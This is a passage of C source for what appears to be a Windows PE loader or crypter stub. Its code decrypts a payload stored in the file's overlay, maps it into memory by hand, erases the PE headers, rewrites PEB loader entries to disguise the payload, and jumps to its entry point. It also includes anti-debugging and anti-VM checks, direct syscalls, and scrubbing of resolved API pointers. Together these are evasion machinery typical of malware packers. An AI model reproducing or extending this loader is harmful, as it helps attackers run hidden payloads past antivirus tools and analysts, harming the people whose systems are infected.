            NT_CUR_PROCESS, &gAdr, &gSz, PAGE_NOACCESS, &gOlp));
    }//* GUARD

    /* Unknown stage interpreted as anomaly */
    return TRUE;
}
#endif /* USING_ANTI_DEBUG */




/* Terminate current process with status code,
   Uses only in BootStrap */
#define NT_EXIT(status) do {             \
    bsExitStatus__ = (NTSTATUS)(status); \
    goto LB_ret;                         \
} while (0)


/* Map embedded payload.
   Returns EXE entry point (0 forces #PF).
   DLLs exit inside. */
ULONG_PTR BootStrap(VOID) {
    NTSTATUS bsExitStatus__ = STATUS_SUCCESS;

    ULONG_PTR AddrOfEntryPoint = 0;

#if (USING_ANTI_VM || USING_ANTI_DEBUG)
    /* AVD - Anti Vm & Debug */
    volatile BOOLEAN DEC_ALIGN_BUF bufAVD__[ALIGN_STACK_SIZE];

    /* Single +1 shift breaks alignment */
    volatile BOOLEAN *ptrAVD__ = bufAVD__;
#endif /* USING_ANTI_VM, USING_ANTI_DEBUG */


    const PMN_PEB peb = (PMN_PEB)GET_PEB64_PTR();

#if (USING_ANTI_DEBUG)
    AVD_CHECK_(ptrAVD__, AntiDebugStage(ADB_STAGE_PREAPI, peb, NULL));
#endif /* USING_ANTI_DEBUG */

#if (USING_ANTI_VM)
    AVD_CHECK_(ptrAVD__, AntiVmStage(AVM_STAGE_CPUID));
#endif /* USING_ANTI_VM */


    IF_UNLIKE (!InitNtdllApi(peb))
        NT_EXIT(STATUS_PROCEDURE_NOT_FOUND);

#if (USING_DIRECT_SYSCALL)
{//* EXTRACT SYSCALL NUMBERS
    NT_INIT_SSN(NtTerminateProcess);
    NT_INIT_SSN(NtClose);

    NT_INIT_SSN(NtAllocateVirtualMemory);
    NT_INIT_SSN(NtProtectVirtualMemory);
    NT_INIT_SSN(NtFreeVirtualMemory);

#if (USING_ANTI_VM)
    NT_INIT_SSN(NtOpenKey);
    NT_INIT_SSN(NtEnumerateKey);
#endif /* USING_ANTI_VM */

    NT_INIT_SSN(NtOpenFile);
    NT_INIT_SSN(NtReadFile);
    NT_INIT_SSN(NtQueryInformationFile);

    NT_INIT_SSN(NtQueryInformationProcess);
}//* EXTRACT SYSCALL NUMBERS
#endif /* USING_DIRECT_SYSCALL */


#if (USING_ANTI_DEBUG)
    AVD_CHECK_(ptrAVD__, AntiDebugStage(ADB_STAGE_NTAPI, peb, NULL));
#endif /* USING_ANTI_DEBUG */

#if (USING_ANTI_VM)
    AVD_CHECK_(ptrAVD__, AntiVmStage(AVM_STAGE_ACPIOEM));
    AVD_CHECK_(ptrAVD__, AntiVmStage(AVM_STAGE_PCIVEN));
#endif /* USING_ANTI_VM */


    /* Overlay layout
        1: total_len : DAT_LEN_SZ
        2: key_size  : DAT_KEY_SZ
        3: key       : PE_KEY
        4: raw_len   : DAT_LEN_SZ
        5: payload   : PE_EXE
    */
    PBYTE PE_DAT = ReadOverLay();
    IF_UNLIKE (!PE_DAT) NT_EXIT(STATUS_FILE_CORRUPT_ERROR);


    const UINT32 PE_DAT_SZ = *(PUINT32)PE_DAT;
    const BYTE   PE_KEY_SZ = *(PE_DAT + DAT_LEN_SZ);

    const UINT32 RW_EXE_SZ = *(PUINT32)(
        (PE_DAT     + DAT_LEN_SZ) +
        (DAT_KEY_SZ + PE_KEY_SZ )
    );
    const UINT32 DT_EXE_SZ = PE_DAT_SZ - (UINT32)(
        (DAT_LEN_SZ + DAT_KEY_SZ) +
        (PE_KEY_SZ  + DAT_LEN_SZ)
    );


    const UINT32 PE_EXE_SZ = MAX(DT_EXE_SZ, RW_EXE_SZ);

    const BYTE *PE_KEY = PE_DAT + (DAT_LEN_SZ + DAT_KEY_SZ);
    const BYTE *PE_EXE = PE_KEY + (PE_KEY_SZ  + DAT_LEN_SZ);


    PVOID buf = NULL;
{//* ALLOCATE DATA BUFFER
    SIZE_T bsz = (SIZE_T)PE_EXE_SZ;

    IF_NTFAIL (G_pNtAllocateVirtualMemory(
        NT_CUR_PROCESS, &buf, 0, &bsz,
        NT_ALLOC_FLG, PAGE_READWRITE
    )) NT_EXIT(STATUS_MEMORY_NOT_ALLOCATED);


    UnPackData(
        (PBYTE)buf, PE_EXE_SZ,
        PE_EXE,     DT_EXE_SZ,
        PE_KEY,     PE_KEY_SZ - 1 // Key size to mask for power-of-two indexing
    );

    /* Release unpacked file data buffer */
    FreeNtBuf((PVOID*)&PE_DAT);
}//* ALLOCATE DATA BUFFER



    CONST_PTR(IMAGE_NT_HEADERS64) hdNt =
        RVA(PIMAGE_NT_HEADERS64, buf, DOS_LFANEW(buf));

    CONST_PTR(IMAGE_FILE_HEADER)       hdFl  = &hdNt->FileHeader;
    CONST_PTR(IMAGE_OPTIONAL_HEADER64) hdOpt = &hdNt->OptionalHeader;


    const BOOLEAN imgNoReloc = IMAGE_NO_RELOC(hdFl);
    const BOOLEAN imgIsDll   = IMAGE_IS_DLL(hdFl);

    /* Skip guard page for no-reloc images to keep exact ImageBase */

    PVOID img;
{//* ALLOCATE IMAGE
    SIZE_T isz = (SIZE_T)hdOpt->SizeOfImage;

    IF_UNLIKE (imgNoReloc) {
        img = (PVOID)hdOpt->ImageBase;
    }
    else {
        img  = NULL;
        isz += PAGE_GUARD_SIZE;
    }

    IF_NTFAIL (G_pNtAllocateVirtualMemory(
        NT_CUR_PROCESS, &img, 0, &isz,
        NT_ALLOC_FLG, PAGE_READWRITE
    )) NT_EXIT(STATUS_MEMORY_NOT_ALLOCATED);
}//* ALLOCATE IMAGE


    /* Advance past guard page to image base */
    IF_LIKE (!imgNoReloc) {
        #if (USING_ANTI_DEBUG)
            (VOID)AntiDebugStage(ADB_STAGE_GUARD, NULL, img);
        #endif /* USING_ANTI_DEBUG */

        img = RVA(PVOID, img, PAGE_GUARD_SIZE);
    }


    CopyImageData(img, buf, hdNt);
    ApplyImageRelocations(img, hdOpt);

    InitImageSecurityCookie(img, hdOpt);

    IF_UNLIKE (!InitImageExceptionTable(img, hdOpt))
        NT_EXIT(STATUS_UNHANDLED_EXCEPTION);

    IF_UNLIKE (!ProcessImageImports(img, hdOpt))
        NT_EXIT(STATUS_DLL_NOT_FOUND);


#if (USING_ERASE_PE_HEADERS)
{//* ERASE PE HEADERS
    CONST_PTR(IMAGE_NT_HEADERS64) erHdNt__ =
        RVA(PIMAGE_NT_HEADERS64, img, DOS_LFANEW(img));

    REP_STOSB_ZEROS(img, erHdNt__->OptionalHeader.SizeOfHeaders);
}//* ERASE PE HEADERS
#endif /* USING_ERASE_PE_HEADERS */


    IF_UNLIKE (!SetImageSectionsPermission(img, hdNt))
        NT_EXIT(STATUS_SECTION_PROTECTION);


    /* Calculate entry point virtual address */
    AddrOfEntryPoint = RVA(ULONG_PTR, img, hdOpt->AddressOfEntryPoint);


    /* Update PEB/Ldr with new image metadata (for EXE only) */
    IF_LIKE (!imgIsDll) {
        peb->ImageBaseAddress = img;

        const PMN_LDR_DATA_TABLE_ENTRY ldrEnt = CONTAINING_RECORD(
            peb->Ldr->InMemoryOrderModuleList.Flink,
            MN_LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks
        );

        ldrEnt->DllBase     = img;
        ldrEnt->EntryPoint  = (PVOID)AddrOfEntryPoint;
        ldrEnt->SizeOfImage = (ULONG)hdOpt->SizeOfImage;
    }


    ExecuteImageTLS(img, hdOpt);

    /* Release unpacked image buffer */
    FreeNtBuf(&buf);


    /* Scrub resolved function pointers from memory */

    G_pNtClose                   = NULL;

    G_pNtAllocateVirtualMemory   = NULL;
    G_pNtProtectVirtualMemory    = NULL;
    G_pNtFreeVirtualMemory       = NULL;

#if (USING_ANTI_VM)
    G_pNtOpenKey                 = NULL;
    G_pNtEnumerateKey            = NULL;
#endif /* USING_ANTI_VM */

    G_pNtOpenFile                = NULL;
    G_pNtReadFile                = NULL;
    G_pNtQueryInformationFile    = NULL;

    G_pNtQueryInformationProcess = NULL;

    G_pLdrLoadDll                = NULL;
    G_pLdrGetProcedureAddress    = NULL;
    G_pRtlAddFunctionTable       = NULL;


    /* Transfer control to DLL entry point */
    IF_UNLIKE (imgIsDll) {
        BOOL resDll = CALL_ENTRY_DLL(AddrOfEntryPoint, img);

        /* */
        AddrOfEntryPoint = 0;

        NT_EXIT((resDll)? STATUS_SUCCESS : STATUS_DLL_INIT_FAILED);
    }


    G_pNtTerminateProcess = NULL;

    /* */

LB_ret:
    IF_UNLIKE (G_pNtTerminateProcess)
        (VOID)G_pNtTerminateProcess(NT_CUR_PROCESS, bsExitStatus__);

    return AddrOfEntryPoint;
} // End of BootStrap




///===========================///
/// *-----[ENTRY POINT]-----* ///
///===========================///
DEC_ATTR(naked, noreturn)
VOID PeldrEntry(VOID) {
    DEC_ASM (
        "subq $40, %rsp\n\t" // 1. Shadow (32) + align (8) => 0 mod 16 before call
        "call BootStrap\n\t" // 2. Map image; RAX = OEP (EXE) or 0 (#PF); DLL exits inside
        "addq $40, %rsp\n\t" // 3. Unwind frame => restore 8 mod 16 parity

        "jmpq *%rax\n\t"     // 4. Tail jump to RAX (no return push)
    );
    UNREACHABLE_();
} // End of PeldrEntry
